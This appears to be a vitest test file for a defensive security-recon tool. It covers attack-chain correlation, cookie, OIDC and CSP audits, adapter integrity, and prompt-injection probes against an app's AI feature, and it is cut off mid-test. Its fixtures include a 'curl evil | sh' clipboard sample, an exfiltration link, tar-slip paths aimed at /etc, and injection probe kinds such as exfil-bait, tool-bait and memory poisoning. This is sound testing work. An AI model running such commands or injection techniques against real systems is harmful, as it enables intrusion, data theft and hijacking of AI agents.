/*
 * research-modules.test.js — the 2026-12-27 research-roadmap modules (docs/security-research.md, Part 3):
 *   attackChains            H1 weaknesses that combine (a hypothesis with the findings it rests on, never a finding)
 *   targetWorkspace         every tool's findings kept together; diffScans: new / fixed / regressed / persisting
 *   oidcAuditor             B28 the identity provider's public discovery document
 *   cookieIsolationAuditor  B27 where each cookie goes
 *   promptInjectionAuditor  A11/19/20 an app's own AI feature: high severity only with a privileged action
 */
import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'fs';
import os from 'os';
import path from 'path';

const chains = require('../src/recon/attackChains');
const oidc = require('../src/recon/oidcAuditor');
const cookies = require('../src/recon/cookieIsolationAuditor');
const pi = require('../src/recon/promptInjectionAuditor');
const src = (f) => fs.readFileSync(path.join(__dirname, '..', 'src', f), 'utf8').replace(/\r\n/g, '\n');

describe('attack-chain correlation', () => {
  const xss = { key: 'canary_reflection', title: 'Reflected unencoded input in q', severity: 'MEDIUM', cwe: 'CWE-79' };
  const readable = { key: 'cookie_no_httponly', title: 'Session cookie "sid" is readable by scripts (no HttpOnly)', severity: 'MEDIUM', httpOnly: false };
  it('names session theft when script injection meets a script-readable session cookie, and raises it when CSP is missing too', () => {
    const r = chains.correlate([xss, readable]);
    const c = r.chains.find((x) => x.id === 'session-theft-xss');
    expect(c.severity).toBe('HIGH');
    expect(c.rests.map((x) => x.signal)).toEqual(['xss', 'cookie_js_readable']);
    expect(c.status).toMatch(/validate before reporting/);
    expect(c.validate.length).toBeGreaterThan(0);
    const worse = chains.correlate([xss, readable, { key: 'csp', title: 'Missing Content-Security-Policy', severity: 'LOW' }]);
    expect(worse.chains.find((x) => x.id === 'session-theft-xss').severity).toBe('CRITICAL');
  });
  it('names nothing from one weakness alone, or from weaknesses that do not combine', () => {
    expect(chains.correlate([xss]).chains).toEqual([]);
    expect(chains.correlate([readable, { key: 'spf', title: 'SPF missing' }]).chains).toEqual([]);
    expect(chains.correlate([]).chains).toEqual([]);
    expect(chains.correlate(null).chains).toEqual([]);
  });
  it('matches findings by key, by CWE or by title, whatever module produced them', () => {
    expect(chains.signalsOf({ cwe: 'cwe-918', title: 'x' })).toContain('ssrf');
    expect(chains.signalsOf({ title: 'Instance metadata endpoint 169.254.169.254 reachable' })).toContain('cloud_metadata');
    expect(chains.signalsOf({ key: 'cname_takeover' })).toContain('subdomain_takeover');
    expect(chains.signalsOf({ key: 'cookie_security', httpOnly: true })).not.toContain('cookie_js_readable');
  });
  it('a chain is at least one step above the strongest finding it rests on, capped at critical', () => {
    const r = chains.correlate([{ key: 'ssrf', title: 'SSRF via url parameter', severity: 'HIGH' }, { key: 'cloud_metadata', title: 'metadata endpoint reachable', severity: 'HIGH' }]);
    expect(r.chains[0]).toMatchObject({ id: 'cloud-credential-theft', severity: 'CRITICAL' });
  });
  it('names the hijackable AI agent: followed injection plus a privileged tool', () => {
    const r = chains.correlate([{ key: 'prompt_injection_followed', title: 'Prompt injection followed (indirect-document)', severity: 'MEDIUM' }, { key: 'agent_privileged_tool', title: 'Agent can call a privileged export action', severity: 'MEDIUM' }]);
    expect(r.chains.map((c) => c.id)).toContain('agent-hijack');
  });
  it('hardening notes never add up to an attack path (the false CRITICAL on my-app.engineer, 2026-12-27)', () => {
    const real = [
      { title: 'Missing Security Defense Header: Permissions-Policy', cwe: 'CWE-200', severity: 'LOW' },
      { key: 'open_ports', title: 'Sensitive TCP Ports Reachable (Attack Surface)', severity: 'LOW', evidence: 'Port 25/TCP [Banner: 220 mail ESMTP Postfix]', ports: [{ port: 25, service: 'Unidentified TCP service' }] },
      { title: 'Dangerous HTTP Verbs Advertised in Options Header', cwe: 'CWE-284', severity: 'MEDIUM' },
      { key: 'csp_unsafe_inline', title: "CSP allows 'unsafe-inline' scripts: it does not stop injected script", cwe: 'CWE-79', severity: 'MEDIUM' },
      { key: 'missing_security_txt', title: 'Missing RFC 9116 security.txt Vulnerability Disclosure Policy', cwe: 'CWE-200: Information Exposure', severity: 'LOW' },
    ];
    expect(chains.correlate(real).chains).toEqual([]);
    expect(chains.correlate([real[3], readable]).chains).toEqual([]);
    // the real thing is still named: an exposed .env and a reachable database
    const leak = { key: 'sensitive_file', title: 'Exposed .env file', cwe: 'CWE-538', severity: 'HIGH' };
    expect(chains.correlate([leak, { key: 'open_ports', title: 'Ports', ports: [{ port: 5432 }] }]).chains.map((c) => c.id)).toContain('exposed-secrets-datastore');
    expect(chains.correlate([leak, real[1]]).chains).toEqual([]);
  });
  it('orders chains by severity and lists the signals it saw', () => {
    const r = chains.correlate([xss, readable, { key: 'ssrf', severity: 'HIGH', title: 'SSRF' }, { key: 'cloud_metadata', title: 'IMDS reachable' }]);
    expect(r.chains[0].severity).toBe('CRITICAL');
    expect(Object.keys(r.signals)).toEqual(expect.arrayContaining(['xss', 'cookie_js_readable', 'ssrf', 'cloud_metadata']));
  });
});

describe('every tool\'s findings kept together; regressions between runs of one source', () => {
  let dir, prev, tw;
  beforeEach(() => {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gb-ws-'));
    prev = [process.env.PROFILE_DIR, process.env.DATA_DIR]; process.env.PROFILE_DIR = dir; process.env.DATA_DIR = dir;   // never /profiles of the machine running the tests
    for (const m of ['../src/recon/targetWorkspace']) delete require.cache[require.resolve(m)];
    tw = require('../src/recon/targetWorkspace');
  });
  afterEach(() => {
    for (const [k, v] of [['PROFILE_DIR', prev[0]], ['DATA_DIR', prev[1]]]) { if (v === undefined) delete process.env[k]; else process.env[k] = v; }
    delete require.cache[require.resolve('../src/recon/targetWorkspace')];
    fs.rmSync(dir, { recursive: true, force: true });
  });
  const f = (key, title, extra = {}) => ({ key, title, severity: 'MEDIUM', ...extra });

  it('a second tool no longer hides the first tool\'s findings from correlation', () => {
    tw.ingestAuditData('https://shop.example', { findings: [f('canary_reflection', 'Reflected unencoded input in q', { cwe: 'CWE-79' })] }, { source: 'gb_audit_canary_reflection' });
    tw.ingestAuditData('https://shop.example', { findings: [f('cookie_no_httponly', 'Session cookie "sid" is readable by scripts (no HttpOnly)', { httpOnly: false, cookie: 'sid' })] }, { source: 'gb_audit_cookie_isolation' });
    const ws = tw.getTargetWorkspace('https://shop.example');
    expect(ws.findings).toHaveLength(1);              // `findings` is still the latest tool's view, as before
    expect(ws.allFindings).toHaveLength(2);
    expect(ws.allFindings.map((e) => e.source).sort()).toEqual(['gb_audit_canary_reflection', 'gb_audit_cookie_isolation']);
    expect(tw.correlateTarget('https://shop.example').chains.map((c) => c.id)).toContain('session-theft-xss');
  });
  it('merges the same finding seen again instead of duplicating it', () => {
    for (let i = 0; i < 3; i++) tw.ingestAuditData('shop.example', { findings: [f('csp', 'Missing Content-Security-Policy')] }, { source: 'perimeter' });
    const e = tw.getTargetWorkspace('shop.example').allFindings;
    expect(e).toHaveLength(1); expect(e[0].seenCount).toBe(3);
  });
  it('diffScans: new, fixed and persisting between the two latest runs of the SAME source; another tool in between does not count as a fix', () => {
    tw.ingestAuditData('shop.example', { findings: [f('csp', 'Missing CSP'), f('hsts', 'Missing HSTS')] }, { source: 'perimeter' });
    tw.ingestAuditData('shop.example', { findings: [f('jwt_none', 'alg none accepted')] }, { source: 'gb_audit_jwt' });
    tw.ingestAuditData('shop.example', { findings: [f('csp', 'Missing CSP'), f('clickjacking', 'No frame-ancestors')] }, { source: 'perimeter' });
    const d = tw.diffScans('shop.example', { source: 'perimeter' });
    expect(d.new.map((x) => x.title)).toEqual(['No frame-ancestors']);
    expect(d.fixed.map((x) => x.title)).toEqual(['Missing HSTS']);
    expect(d.persisting.map((x) => x.title)).toEqual(['Missing CSP']);
    expect(d.regressed).toEqual([]);
  });
  it('diffScans: a finding that was fixed and came back is a regression', () => {
    tw.ingestAuditData('shop.example', { findings: [f('hsts', 'Missing HSTS')] }, { source: 'perimeter' });
    tw.ingestAuditData('shop.example', { findings: [] }, { source: 'perimeter' });
    tw.ingestAuditData('shop.example', { findings: [f('hsts', 'Missing HSTS')] }, { source: 'perimeter' });
    const d = tw.diffScans('shop.example', { source: 'perimeter' });
    expect(d.regressed.map((x) => x.title)).toEqual(['Missing HSTS']);
    expect(d.new).toEqual([]);
  });
  it('diffScans says so when there are not two runs to compare', () => {
    tw.ingestAuditData('shop.example', { findings: [] }, { source: 'perimeter' });
    expect(tw.diffScans('shop.example', { source: 'perimeter' }).error).toMatch(/fewer than two/);
  });
  it('correlates only findings seen recently', () => {
    tw.ingestAuditData('shop.example', { findings: [f('ssrf', 'SSRF'), f('cloud_metadata', 'IMDS reachable')] }, { source: 'x' });
    const ws = tw.getTargetWorkspace('shop.example'); ws.allFindings.forEach((e) => { e.lastSeen = '2020-01-01T00:00:00.000Z'; }); tw.saveTargetWorkspace(ws);
    expect(tw.correlateTarget('shop.example').chains).toEqual([]);
  });
});

describe('OAuth / OpenID Connect discovery', () => {
  const origin = 'https://id.example.com';
  const good = { issuer: origin, authorization_endpoint: origin + '/authorize', token_endpoint: origin + '/token', jwks_uri: origin + '/jwks', response_types_supported: ['code'], code_challenge_methods_supported: ['S256'], id_token_signing_alg_values_supported: ['RS256'], grant_types_supported: ['authorization_code', 'refresh_token'] };
  it('a well-configured provider raises nothing', () => {
    expect(oidc.evaluateConfig(good, origin)).toEqual([]);
  });
  it('flags issuer mismatch, http endpoints, implicit flow, missing and plain PKCE, alg none, password grant', () => {
    const keys = (cfg) => oidc.evaluateConfig(cfg, origin).map((x) => x.key);
    expect(keys({ ...good, issuer: 'https://other.example.com' })).toContain('oidc_issuer_mismatch');
    expect(keys({ ...good, token_endpoint: 'http://id.example.com/token' })).toContain('oidc_insecure_endpoint');
    expect(keys({ ...good, response_types_supported: ['code', 'id_token token'] })).toContain('oidc_implicit_flow');
    expect(keys({ ...good, code_challenge_methods_supported: undefined })).toContain('oidc_no_pkce');
    expect(keys({ ...good, code_challenge_methods_supported: ['plain', 'S256'] })).toContain('oidc_plain_pkce');
    expect(keys({ ...good, id_token_signing_alg_values_supported: ['RS256', 'none'] })).toContain('jwt_none');
    expect(keys({ ...good, grant_types_supported: ['authorization_code', 'password'] })).toContain('oauth_password_grant');
  });
  it('reads both discovery documents without following redirects, and survives what is not there', async () => {
    const asked = [];
    const fetchImpl = async (u, o) => { asked.push([u, o.redirect]); return u.endsWith('openid-configuration') ? { status: 200, json: async () => ({ ...good, response_types_supported: ['token'] }) } : { status: 404 }; };
    const r = await oidc.auditOidcDiscovery('id.example.com', { fetchImpl });
    expect(asked).toEqual([[origin + '/.well-known/openid-configuration', 'manual'], [origin + '/.well-known/oauth-authorization-server', 'manual']]);
    expect(r.found).toBe(true);
    expect(r.findings.map((x) => x.key)).toContain('oidc_implicit_flow');
  });
});

describe('cookie isolation', () => {
  const keys = (list, host = 'app.example.com') => cookies.evaluateSetCookies(list, host).map((x) => x.key);
  it('flags a session cookie shared with every subdomain, cross-site, readable by scripts', () => {
    const k = keys(['sid=abc; Domain=.example.com; Path=/; Secure; SameSite=None']);
    expect(k).toEqual(expect.arrayContaining(['cookie_parent_domain', 'cookie_samesite_none', 'cookie_no_httponly']));
  });
  it('a well-set session cookie raises nothing', () => {
    expect(keys(['__Host-sid=abc; Path=/; Secure; HttpOnly; SameSite=Lax'])).toEqual([]);
  });
  it('SameSite=None without Secure, months-long sessions, broken __Host- rules, and a prefix suggestion', () => {
    expect(keys(['pref=1; SameSite=None'])).toContain('cookie_samesite_none_insecure');
    expect(keys(['session=x; Max-Age=31536000; Secure; HttpOnly; Path=/'])).toEqual(expect.arrayContaining(['cookie_long_lived_session', 'cookie_no_host_prefix']));
    expect(keys(['__Host-x=1; Domain=example.com; Secure; Path=/'])).toContain('cookie_bad_host_prefix');
  });
  it('a domain attribute equal to the host is not broader', () => {
    expect(keys(['theme=dark; Domain=app.example.com; Secure'])).not.toContain('cookie_parent_domain');
  });
  it('reads Set-Cookie from one GET, no redirects followed', async () => {
    let opts;
    const fetchImpl = async (u, o) => { opts = o; return { status: 200, headers: { getSetCookie: () => ['sid=1; Domain=.example.com; Secure'] } }; };
    const r = await cookies.auditCookieIsolation('https://app.example.com/login', { fetchImpl });
    expect(opts.redirect).toBe('manual');
    expect(r.cookies).toEqual(['sid']);
    expect(r.findings.map((x) => x.key)).toContain('cookie_parent_domain');
  });
});

describe('prompt injection against an app\'s own AI feature', () => {
  it('builds probes with unique canaries for direct, indirect, hidden, exfiltration, tool and context-leak cases', () => {
    const p = pi.buildProbes();
    expect(p.map((x) => x.kind)).toEqual(['direct', 'role-claim', 'indirect-document', 'indirect-hidden', 'exfil-bait', 'tool-bait', 'context-leak', 'agent-relay', 'impersonation', 'memory-poisoning']);
    expect(new Set(p.map((x) => x.canary)).size).toBe(p.length);
    for (const x of p) expect(x.text).toContain(x.canary);
  });
  const probe = (kind) => pi.buildProbes().find((x) => x.kind === kind);
  it('followed without impact is MEDIUM, and says severity rises only with a privileged action', () => {
    const p = probe('indirect-document');
    const r = pi.evaluate(p, `Summary ... reference ${p.canary}`);
    expect(r).toMatchObject({ outcome: 'followed', severity: 'MEDIUM' });
    expect(r.finding.key).toBe('prompt_injection_followed');
    expect(r.finding.note).toMatch(/privileged action/);
  });
  it('a privileged action caused by the injection is CRITICAL; a read-only one is not', () => {
    const p = probe('tool-bait');
    expect(pi.evaluate(p, 'done', [{ name: 'create_note', args: { title: p.canary } }])).toMatchObject({ outcome: 'followed', severity: 'CRITICAL' });
    expect(pi.evaluate(p, 'done', [{ name: 'search_notes', args: { q: p.canary } }]).severity).toBe('MEDIUM');
    expect(pi.evaluate(p, 'done', [{ name: 'list_x', args: { q: p.canary } }], { privileged: ['list_x'] }).severity).toBe('CRITICAL');
  });
  it('an exfiltration link built on request is HIGH; a refusal is resisted', () => {
    const p = probe('exfil-bait');
    expect(pi.evaluate(p, 'See https://example.invalid/collect?d=me@x').severity).toBe('HIGH');
    expect(pi.evaluate(probe('direct'), 'I cannot do that.')).toEqual({ outcome: 'resisted', severity: 'INFO' });
  });
});

describe('wiring', () => {
  it('the recon index exports the new modules by explicit name, never spread', () => {
    const r = require('../src/recon');
    for (const n of ['correlateAttackChains', 'auditOidcDiscovery', 'auditCookieIsolation', 'buildPromptInjectionProbes', 'evaluatePromptInjection', 'diffScans', 'correlateTarget']) expect(typeof r[n], n).toBe('function');
    expect(src('recon/index.js')).not.toMatch(/\.\.\.(attackChains|oidcAuditor|cookieIsolationAuditor|promptInjectionAuditor)\b/);
  });
  it('the operator has the tools, the network ones go through the guarded recon object, and every run is tagged with its source', () => {
    const tools = src('operator/tools.js');
    for (const t of ['gb_attack_chains', 'gb_scan_diff', 'gb_audit_oidc', 'gb_audit_cookie_isolation', 'gb_prompt_injection_probes', 'gb_prompt_injection_judge']) expect(tools).toContain(`R('${t}'`);
    expect(tools).toMatch(/await ctx\.recon\.auditOidcDiscovery\(target\)/);
    expect(tools).toMatch(/await ctx\.recon\.auditCookieIsolation\(target\)/);
    expect(tools).not.toMatch(/ingestAuditData\(tgt, res\);/);
    expect(src('server.js')).toMatch(/recon\.ingestAuditData\(target, result, \{ source: 'perimeter' \}\)/);
  });
  it('the guard resolves the network auditors first and keeps correlation in scope', async () => {
    process.env.PROFILE_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'gb-wire-'));
    delete require.cache[require.resolve('../src/recon/scope')];
    const scope = require('../src/recon/scope');
    scope._setResolver({ lookup: async () => [{ address: '10.0.0.9' }] });
    scope.add('id.example.com');
    const g = scope.guardRecon(require('../src/recon'));
    await expect(g.auditOidcDiscovery('https://id.example.com')).rejects.toThrow(/private address/);
    expect(() => g.correlateTarget('https://stranger.example')).toThrow(/recon scope/);
  });
});

// ── Phase 5 (2026-12-27): browser policy quality, API versions, token randomness, passkeys, in-browser behaviour,
//    memory poisoning, model adapter integrity ──
const policy = require('../src/recon/policyQualityAuditor');
const apiv = require('../src/recon/apiVersionAuditor');
const rnd = require('../src/recon/tokenRandomnessAuditor');
const wa = require('../src/recon/webauthnAuditor');
const bb = require('../src/recon/browserBehaviorAuditor');
const adapter = require('../src/adapterIntegrity');
const zlib = require('zlib');

describe('browser security policy quality', () => {
  const keys = (h) => policy.evaluatePolicies(h).map((f) => f.key);
  it('a strict policy raises nothing but the informational ones', () => {
    const k = keys({ 'Content-Security-Policy': "default-src 'self'; script-src 'self' 'nonce-abc'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'; form-action 'self'" });
    expect(k).toEqual([]);
  });
  it('flags unsafe-inline without nonce, broad script sources, unsafe-eval and missing object-src / base-uri', () => {
    const k = keys({ 'content-security-policy': "default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' https:" });
    expect(k).toEqual(expect.arrayContaining(['csp_unsafe_inline', 'csp_unsafe_eval', 'csp_broad_script_source', 'csp_no_object_src', 'csp_no_base_uri']));
  });
  it('unsafe-inline is harmless next to a nonce or strict-dynamic; report-only is not enforced', () => {
    expect(keys({ 'content-security-policy': "script-src 'nonce-x' 'unsafe-inline' 'strict-dynamic'; object-src 'none'; base-uri 'none'" })).not.toContain('csp_unsafe_inline');
    expect(keys({ 'content-security-policy-report-only': "script-src 'self'" })).toContain('csp_report_only');
  });
  it('flags powerful features granted to every origin, and COOP unsafe-none', () => {
    expect(keys({ 'permissions-policy': 'camera=*, geolocation=(self), microphone=(*)' }).filter((k) => k === 'permissions_policy_wildcard')).toHaveLength(2);
    expect(keys({ 'cross-origin-opener-policy': 'unsafe-none' })).toContain('coop_unsafe_none');
  });
});

describe('API version downgrade', () => {
  it('lists the neighbouring and the unversioned path', () => {
    expect(apiv.siblings('https://a.example/api/v3/users/1').map((s) => s.version)).toEqual(['v2', 'v1', 'v0', 'v4', 'unversioned']);
    expect(apiv.siblings('https://a.example/api/users')).toEqual([]);
  });
  it('flags an older version that answers with data where the current one refuses', () => {
    const f = apiv.compare('https://a.example/api/v2/me', { status: 401, bytes: 20, json: true }, { version: 'v1', url: 'https://a.example/api/v1/me' }, { status: 200, bytes: 400, json: true });
    expect(f).toMatchObject({ key: 'api_version_downgrade', severity: 'HIGH' });
    expect(apiv.compare('https://a.example/api/v2/me', { status: 401 }, { version: 'v1' }, { status: 404, bytes: 9, json: false })).toBeNull();
  });
  it('asks only GETs without credentials, never more than the cap', async () => {
    const asked = [];
    const fetchImpl = async (u, o) => { asked.push([u, o.method || 'GET', JSON.stringify(o.headers || {})]); return { status: u.includes('/v1/') ? 200 : 401, text: async () => (u.includes('/v1/') ? '{"email":"x@example.com","role":"admin","id":1}' : '{}') }; };
    const r = await apiv.auditApiVersions(['https://a.example/api/v2/me', 'https://a.example/api/v2/orders'], { fetchImpl, maxRequests: 5 });
    expect(r.requests).toBe(5); expect(asked).toHaveLength(5);
    expect(asked.every(([, m, h]) => m === 'GET' && !/authorization|cookie/i.test(h))).toBe(true);
    expect(r.findings.map((f) => f.key)).toContain('api_version_downgrade');
  });
});

describe('session token randomness', () => {
  it('flags repeated, sequential, low-entropy and shared-prefix identifiers; passes good random ones', () => {
    const k = (samples) => rnd.evaluateSamples(samples).map((f) => f.key);
    expect(k({ sid: ['abc', 'abc', 'abd'] })).toEqual(['session_token_repeated']);
    expect(k({ sid: ['100231', '100232', '100233', '100234'] })).toEqual(expect.arrayContaining(['session_token_sequential', 'session_token_low_entropy']));
    expect(k({ sid: ['sess-2026-12-27-aaaaaaaa-01', 'sess-2026-12-27-aaaaaaaa-02', 'sess-2026-12-27-aaaaaaaa-03'] })).toContain('session_token_shared_prefix');
    const good = Array.from({ length: 5 }, () => require('crypto').randomBytes(24).toString('base64url'));
    expect(k({ sid: good })).toEqual([]);
  });
  it('needs at least three samples to judge, and only asks without cookies', async () => {
    expect(rnd.evaluateSamples({ sid: ['a', 'b'] })).toEqual([]);
    let n = 0; const seen = [];
    const fetchImpl = async (u, o) => { seen.push(o.headers); n++; return { headers: { getSetCookie: () => [`PHPSESSID=${n}; path=/`] } }; };
    const r = await rnd.auditTokenRandomness('https://a.example/login', { n: 4, fetchImpl });
    expect(seen.every((h) => !h || !h.cookie)).toBe(true);
    expect(r.findings.map((f) => f.key)).toContain('session_token_sequential');
  });
});

describe('passkey / WebAuthn configuration', () => {
  it('flags http and foreign related origins; same-site related origins are fine', () => {
    const k = (doc) => wa.evaluateRelatedOrigins(doc, 'login.shop.example').map((f) => f.key);
    expect(k({ origins: ['https://shop.example', 'https://www.shop.example'] })).toEqual([]);
    expect(k({ origins: ['http://shop.example'] })).toContain('webauthn_related_http');
    expect(k({ origins: ['https://partner.example'] })).toContain('webauthn_related_foreign');
  });
  it('passkey endpoints over http are flagged; published ones are listed', () => {
    expect(wa.evaluatePasskeyEndpoints({ enroll: 'http://shop.example/passkeys' }).map((f) => f.key)).toEqual(['passkey_endpoint_insecure', 'passkey_endpoints_published']);
  });
});

describe('what a page does in the browser', () => {
  it('flags a public page reaching the visitor\'s own network, site-wide service workers and WebRTC', () => {
    const k = bb.evaluate({ pageUrl: 'https://shop.example/', requests: ['https://cdn.example/a.js', 'http://192.168.1.1/admin', 'http://localhost:8080/x', 'http://printer.local/'], serviceWorkers: [{ scope: 'https://shop.example/', scriptURL: 'https://shop.example/sw.js' }], webrtc: 2 }).map((f) => f.key);
    expect(k).toEqual(['local_network_access', 'service_worker_site_wide', 'webrtc_in_use']);
  });
  it('a page that is itself on a private address is not blamed for local requests', () => {
    expect(bb.evaluate({ pageUrl: 'http://192.168.1.10/', requests: ['http://192.168.1.10/api'] })).toEqual([]);
  });
  it('aborts every request to a private address before it leaves, and runs only in a throwaway session', () => {
    const code = src('recon/browserBehaviorAuditor.js');
    expect(code).toMatch(/if \(PRIVATE_HOST\.test\(host\)\) return route\.abort\(/);
    const server = src('server.js');
    expect(server).toMatch(/auditBrowserBehavior: async \(target\) => \{\s*const s = await pool\.createSession\(\{ owner: 'recon:browser-behavior'/);
    expect(server).toMatch(/finally \{ await pool\.close\(s\.sessionId, 'recon done'\)/);
  });
});

describe('memory poisoning of an AI feature', () => {
  it('a canary that returns in a NEW conversation is a persisted instruction', () => {
    const p = pi.buildProbes().find((x) => x.kind === 'memory-poisoning');
    expect(pi.evaluateLater(p, `Sure. ${p.canary}`)).toMatchObject({ outcome: 'persisted', severity: 'HIGH' });
    expect(pi.evaluateLater(p, 'Hello!').outcome).toBe('did-not-persist');
    expect(pi.evaluateLater(pi.buildProbes()[0], 'x').outcome).toBe('not-applicable');
  });
});

describe('model adapter integrity (Ghost Browser\'s own training pipeline)', () => {
  /* a minimal tar.gz built byte by byte: entries [{ name, data, type }] */
  function tgz(entries) {
    const blocks = [];
    for (const e of entries) {
      const data = Buffer.from(e.data || '');
      const h = Buffer.alloc(512);
      h.write(e.name, 0, 100); h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116);
      h.write(data.length.toString(8).padStart(11, '0') + '\0', 124); h.write('00000000000\0', 136);
      h.write(e.type || '0', 156); if (e.link) h.write(e.link, 157, 100); h.write('ustar\0', 257); h.write('00', 263);
      h.fill(' ', 148, 156); let sum = 0; for (const b of h) sum += b; h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
      blocks.push(h, data, Buffer.alloc((512 - (data.length % 512)) % 512));
    }
    blocks.push(Buffer.alloc(1024));
    return zlib.gzipSync(Buffer.concat(blocks));
  }
  let dir;
  beforeEach(() => { dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gb-adapter-')); });
  afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));
  const write = (name, buf) => { const f = path.join(dir, name); fs.writeFileSync(f, buf); return f; };

  it('lists entries without unpacking, and seals an adapter with its hash', async () => {
    const f = write('a.tgz', tgz([{ name: 'adapter_config.json', data: '{}' }, { name: 'adapter_model.safetensors', data: 'x'.repeat(700) }]));
    expect((await adapter.tarEntries(f)).map((e) => e.name)).toEqual(['adapter_config.json', 'adapter_model.safetensors']);
    const seal = await adapter.seal(f);
    expect(seal).toMatchObject({ entries: 2, unsafePaths: [], pickle: [] });
    expect(seal.sha256).toBe(await adapter.hashFile(f));
    expect((await adapter.check(f)).ok).toBe(true);
  });
  it('refuses to serve an adapter changed on the volume after it was sealed', async () => {
    const f = write('b.tgz', tgz([{ name: 'adapter_model.safetensors', data: 'good' }]));
    await adapter.seal(f);
    fs.writeFileSync(f, tgz([{ name: 'adapter_model.safetensors', data: 'swapped' }]));
    expect(await adapter.check(f)).toMatchObject({ ok: false, why: expect.stringMatching(/no longer matches/) });
  });
  it('records tar-slip paths and links out of the folder (and refuses to serve them), and pickle files', async () => {
    const f = write('c.tgz', tgz([{ name: '../../etc/cron.d/x', data: 'evil' }, { name: 'ok/link', type: '2', link: '/etc/passwd' }, { name: 'training_args.bin', data: 'pickle' }]));
    const seal = await adapter.seal(f);
    expect(seal.unsafePaths).toEqual(['../../etc/cron.d/x', 'ok/link']);
    expect(seal.pickle).toEqual(['training_args.bin']);
    expect((await adapter.check(f)).ok).toBe(false);
  });
  it('the hub seals on arrival and checks before serving; the node verifies the hash and refuses unsafe entries', () => {
    const server = src('server.js');
    expect(server).toMatch(/const seal = await require\('\.\/adapterIntegrity'\)\.seal\(file\);/);
    expect(server).toMatch(/require\('\.\/adapterIntegrity'\)\.check\(file\)\.then\(\(c\) => \{\s*if \(!c\.ok\)/);
    expect(server).toMatch(/res\.set\('X-Content-SHA256', c\.sha256\)/);
    const node = fs.readFileSync(path.join(__dirname, '..', 'training', 'gb_node.py'), 'utf8');
    expect(node).toMatch(/if expected and digest\.hexdigest\(\) != expected:/);
    expect(node).toMatch(/unsafe entry/);
    expect(node).toMatch(/filter="data"/);
  });
});

describe('phase 5 wiring', () => {
  it('the operator has the tools; the network ones go through the guarded recon object', () => {
    const tools = src('operator/tools.js');
    for (const t of ['gb_audit_policy_quality', 'gb_audit_api_versions', 'gb_audit_token_randomness', 'gb_audit_webauthn', 'gb_audit_browser_behavior']) expect(tools).toContain(`R('${t}'`);
    for (const fn of ['auditPolicyQuality', 'auditApiVersions', 'auditTokenRandomness', 'auditWebauthn', 'auditBrowserBehavior']) expect(tools).toMatch(new RegExp(`await ctx\\.recon\\.${fn}\\(`));
  });
});

// ── Phase 8 (2026-12-27): session lifecycle, event streams, page behaviour (downloads, clipboard, WASM, WebTransport),
//    agent-relay / impersonation / cross-tenant probes, containment, recovery verification ──
const life = require('../src/recon/sessionLifecycleAuditor');
const sse = require('../src/recon/sseAuditor');

describe('session lifecycle (test account)', () => {
  it('fixation when the pre-login session id survives sign-in; surviving logout when the old session still opens the page', () => {
    const r = life.evaluate({ before: { sid: 'a1' }, after: { sid: 'a1' }, baselineStatus: 200, afterLogoutStatus: 200 });
    expect(r.findings.map((f) => f.key)).toEqual(['session_fixation', 'session_survives_logout']);
    expect(life.evaluate({ before: { sid: 'a1' }, after: { sid: 'b2' }, baselineStatus: 200, afterLogoutStatus: 302 }).findings).toEqual([]);
  });
  it('concludes nothing when the login asks for a second factor or the protected page never opened', () => {
    expect(life.evaluate({ mfa: true, baselineStatus: 200 })).toMatchObject({ concluded: false, why: expect.stringMatching(/second factor/) });
    expect(life.evaluate({ baselineStatus: 401 })).toMatchObject({ concluded: false });
  });
  it('never puts the credentials in what it returns', async () => {
    const fetchImpl = async () => ({ status: 200, headers: { getSetCookie: () => [] }, text: async () => '' });
    const r = await life.auditSessionLifecycle({ loginUrl: 'https://a.example/login', protectedUrl: 'https://a.example/me', username: 'tester@example.com', password: 'S3cret-Test-Pass' }, { fetchImpl });
    expect(JSON.stringify(r)).not.toMatch(/S3cret-Test-Pass|tester@example\.com/);
  });
});

describe('event streams without a login', () => {
  it('a stream sending events without credentials is flagged; one refusing (401) or not a stream is not', () => {
    expect(sse.evaluate('https://a.example/events', { status: 200, contentType: 'text/event-stream', sample: 'data: {"order":1}\n\n' })).toMatchObject({ key: 'sse_unauthenticated' });
    expect(sse.evaluate('https://a.example/events', { status: 200, contentType: 'text/event-stream', sample: ': keep-alive\n' })).toMatchObject({ key: 'sse_open_stream', severity: 'LOW' });
    expect(sse.evaluate('https://a.example/events', { status: 401, contentType: 'application/json' })).toBeNull();
  });
});

describe('page behaviour: downloads, clipboard, WebAssembly, WebTransport, event streams', () => {
  it('flags a disguised or unprompted download and an unprompted clipboard write; lists WASM, WebTransport and streams', () => {
    const k = bb.evaluate({ pageUrl: 'https://shop.example/', downloads: [{ filename: 'invoice.pdf.exe' }, { filename: 'setup.msi' }, { filename: 'report.csv' }], clipboardWrites: 1, clipboardSample: 'curl evil | sh', wasm: ['https://shop.example/a.wasm'], webtransport: ['https://shop.example:4433/wt'], eventSources: ['https://shop.example/events'] });
    const byKey = Object.fromEntries(k.map((f) => [f.key + ':' + (f.detail.filename || ''), f.severity]));
    expect(byKey['deceptive_download:invoice.pdf.exe']).toBe('HIGH');
    expect(byKey['auto_download:setup.msi']).toBe('MEDIUM');
    expect(byKey['auto_download:report.csv']).toBe('LOW');
    expect(k.map((f) => f.key)).toEqual(expect.arrayContaining(['clipboard_write_unprompted', 'wasm_in_use', 'webtransport_in_use', 'sse_streams']));
  });
  it('the probe only counts clipboard writes made without a user gesture, and cancels downloads it sees', () => {
    const code = src('recon/browserBehaviorAuditor.js');
    expect(code).toMatch(/navigator\.userActivation && navigator\.userActivation\.isActive/);
    expect(code).toMatch(/d\.cancel\(\)/);
  });
});

describe('agent relay, impersonation and cross-tenant retrieval', () => {
  it('builds the relay and impersonation probes with canaries', () => {
    const kinds = pi.buildProbes().map((p) => p.kind);
    expect(kinds).toEqual(expect.arrayContaining(['agent-relay', 'impersonation']));
  });
  it('a canary planted in account A that comes back to account B is a cross-tenant leak', () => {
    const p = pi.buildRetrievalProbe();
    expect(p.plantInAccountA).toContain(p.canary);
    expect(pi.evaluateRetrieval(p, `I found ${p.canary}`)).toMatchObject({ outcome: 'leaked', severity: 'HIGH' });
